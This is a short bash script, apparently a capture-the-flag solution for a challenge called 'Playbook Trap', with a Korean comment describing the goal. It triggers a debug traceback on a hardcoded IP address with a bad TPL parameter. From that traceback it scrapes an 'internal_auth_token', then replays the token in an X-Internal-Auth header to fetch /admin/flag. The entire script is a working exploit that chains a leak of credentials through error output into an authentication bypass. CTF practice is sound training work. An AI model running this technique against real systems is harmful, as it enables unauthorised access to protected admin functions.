#!/usr/bin/env bash
# Playbook Trap: 디버그 트레이스백에서 내부 토큰을 뽑아 /admin/flag에 헤더로 보낸다.
U=${1:-http://54.180.3.100:32510}
T=$(curl -sS "$U/?TPL=a" | grep -oE "internal_auth_token = '[^']+'" | cut -d"'" -f2)
echo "token: $T"
curl -sS -H "X-Internal-Auth: $T" "$U/admin/flag"; echo
